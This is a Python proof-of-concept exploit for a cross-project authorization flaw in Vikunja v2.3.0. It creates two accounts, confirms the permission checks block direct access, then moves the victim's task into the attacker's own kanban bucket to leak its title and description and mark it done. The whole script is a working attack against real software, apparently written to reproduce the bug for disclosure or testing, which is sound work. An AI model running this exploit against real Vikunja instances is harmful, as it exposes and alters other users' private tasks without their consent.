#!/usr/bin/env python3
"""Vikunja v2.3.0: cross-project task read/write via
POST /api/v1/projects/{own}/views/{view}/buckets/{bucket}/tasks {"task_id": <foreign task>}"""
import json, sys, time, random, string, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"


def req(method, path, token=None, body=None, retry429=True):
    data = json.dumps(body).encode() if body is not None else None
    for _ in range(4):
        r = urllib.request.Request(BASE + path, data=data, method=method)
        r.add_header("Content-Type", "application/json")
        if token:
            r.add_header("Authorization", "Bearer " + token)
        try:
            with urllib.request.urlopen(r, timeout=30) as resp:
                raw = resp.read()
                return resp.status, (json.loads(raw) if raw else None)
        except urllib.error.HTTPError as e:
            raw = e.read()
            try:
                j = json.loads(raw)
            except Exception:
                j = raw.decode(errors="replace")
            if e.code == 429 and retry429:
                print("[i] rate limited, waiting 65s ...")
                time.sleep(65)
                continue
            return e.code, j
    return 429, None


def fail(msg):
    print("FAIL:", msg)
    print("PROOF: FAILED")
    sys.exit(1)


def user(prefix):
    sfx = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    name, pw = f"{prefix}{sfx}", "Sup3r-Secret-Pw!"
    st, j = req("POST", "/register", body={"username": name, "email": f"{name}@example.com", "password": pw})
    if st not in (200, 201):
        fail(f"register {name}: {st} {j}")
    st, j = req("POST", "/login", body={"username": name, "password": pw})
    if st != 200 or "token" not in j:
        fail(f"login {name}: {st} {j}")
    return j["token"]


def kanban(token, pid):
    st, views = req("GET", f"/projects/{pid}/views", token)
    if st != 200:
        fail(f"list views {pid}: {st} {views}")
    kv = [v for v in views if v["view_kind"] == "kanban"][0]
    st, buckets = req("GET", f"/projects/{pid}/views/{kv['id']}/buckets", token)
    if st != 200 or not buckets:
        fail(f"list buckets: {st} {buckets}")
    return kv, buckets


def main():
    alice = user("alice")
    mallory = user("mallory")

    # Alice: private project + secret task (never shared with Mallory)
    st, ap = req("PUT", "/projects", alice, {"title": "Alice private"})
    if st not in (200, 201): fail(f"create project: {st} {ap}")
    SECRET_T, SECRET_D = "ALICE-SECRET-TITLE-7f3a", "alice confidential description 91c2"
    st, at = req("PUT", f"/projects/{ap['id']}/tasks", alice, {"title": SECRET_T, "description": SECRET_D})
    if st not in (200, 201): fail(f"create task: {st} {at}")
    tid = at["id"]
    print(f"[+] alice project {ap['id']} task {tid}")

    # ---- Controls: the permission rules deny Mallory
    st, j = req("GET", f"/tasks/{tid}", mallory)
    print(f"[control] mallory GET /tasks/{tid} -> {st}")
    if st != 403: fail("control read did not return 403")
    st, j = req("POST", f"/tasks/{tid}", mallory, {"title": "pwned", "done": True})
    print(f"[control] mallory POST /tasks/{tid} (update) -> {st}")
    if st != 403: fail("control update did not return 403")
    akv, abuckets = kanban(alice, ap["id"])
    st, j = req("POST", f"/projects/{ap['id']}/views/{akv['id']}/buckets/{abuckets[0]['id']}/tasks", mallory, {"task_id": tid})
    print(f"[control] mallory move task via alice's own project/view/bucket -> {st}")
    if st != 403: fail("control bucket move in alice's project did not return 403")

    # ---- Gap: use Mallory's OWN project/view/bucket in the URL, Alice's task id in the body
    st, mp = req("PUT", "/projects", mallory, {"title": "Mallory project"})
    if st not in (200, 201): fail(f"create mallory project: {st} {mp}")
    mkv, mbuckets = kanban(mallory, mp["id"])
    done_b = mkv.get("done_bucket_id") or 0
    other_b = [b["id"] for b in mbuckets if b["id"] != done_b][0]

    st, j = req("POST", f"/projects/{mp['id']}/views/{mkv['id']}/buckets/{other_b}/tasks", mallory, {"task_id": tid})
    print(f"[gap] mallory move alice task {tid} into own bucket {other_b} -> {st}")
    leaked = (j or {}).get("task") or {} if isinstance(j, dict) else {}
    read_ok = st == 200 and leaked.get("title") == SECRET_T and leaked.get("description") == SECRET_D
    if read_ok:
        print(f"[gap] READ leaked: title={leaked.get('title')!r} description={leaked.get('description')!r} project_id={leaked.get('project_id')}")

    write_ok = False
    if done_b:
        st, j = req("POST", f"/projects/{mp['id']}/views/{mkv['id']}/buckets/{done_b}/tasks", mallory, {"task_id": tid})
        print(f"[gap] mallory move alice task into own DONE bucket {done_b} -> {st}")
        st, at2 = req("GET", f"/tasks/{tid}", alice)
        print(f"[gap] alice sees her task: done={at2.get('done')} project_id={at2.get('project_id')}")
        write_ok = st == 200 and at2.get("done") is True

    if read_ok:
        print("RESULT: unauthorized read of another user's task" + (" and unauthorized write (task marked done)" if write_ok else ""))
        print("PROOF: OK")
        sys.exit(0)
    fail("gap not reproduced")


if __name__ == "__main__":
    main()
